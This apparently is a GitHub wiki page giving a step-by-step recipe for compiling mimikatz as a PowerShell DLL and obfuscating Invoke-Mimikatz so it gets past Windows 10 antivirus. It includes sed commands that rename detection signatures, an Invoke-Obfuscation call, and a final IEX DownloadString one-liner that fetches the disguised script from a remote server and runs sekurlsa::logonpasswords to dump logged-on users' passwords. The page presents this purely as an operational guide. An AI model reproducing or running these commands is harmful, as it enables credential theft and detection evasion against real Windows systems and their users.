Welcome to the mimi wiki!

### Welcome to the mimi wiki!

_mimikatz 2.1.1 (x64) built - Bypass Win 10 (v.1803)_

1.  Install Visual Studio Community 2017 (it is free!):
`Sviluppo di applicazioni desktop con C++ -> Supporto Windows XP per C++`
2. Compile parameter: 
   * "Second_Release_PowerShell-DLL"
   * "x86"
3. Download (on Windows): Invoke-Obfuscation-master
4. Download (on Windows): `https://raw.githubusercontent.com/EmpireProject/Empire/7a39a55f127b1aeb951b3d9d80c6dc64500cacb5/data/module_source/credentials/Invoke-Mimikatz.ps1`
5. Obfuscation 1of3 (on Linux): `base64 -w 0 powerkatz.dll > base64.txt`
6. Obfuscation 2of3 (on Linux) commands:

>      sed -i -e 's/Invoke-Mimikatz/Invoke-Mimidogz/g' Invoke-Mimikatz.ps1
>      sed -i -e '/<#/,/#>/c\\' Invoke-Mimikatz.ps1
>      sed -i -e 's/^[[:space:]]*#.*$//g' Invoke-Mimikatz.ps1
>      sed -i -e 's/DumpCreds/DumpCred/g' Invoke-Mimikatz.ps1
>      sed -i -e 's/ArgumentPtr/NotTodayPal/g' Invoke-Mimikatz.ps1
>      sed -i -e 's/CallDllMainSC1/ThisIsNotTheStringYouAreLookingFor/g' Invoke-Mimikatz.ps1
>      sed -i -e "s/\-Win32Functions \$Win32Functions$/\-Win32Functions \$Win32Functions #\-/g" Invoke-Mimikatz.ps1

7. Obfuscation 3of3 (on Windows): `Invoke-Obfuscation -ScriptPath 'Invoke-Mimidogz.ps1' -Command 'Token\All\1' -Quiet > Kingdom3.ps1`
8. Use Kindgdom3 localy or upload to remot server
9. Command to use: `IEX (New-Object Net.WebClient).DownloadString("https://xxx/Kingdom3.ps1"); Invoke-Mimidogz -Command "privilege::debug"; Invoke-Mimidogz -command "sekurlsa::logonpasswords"`


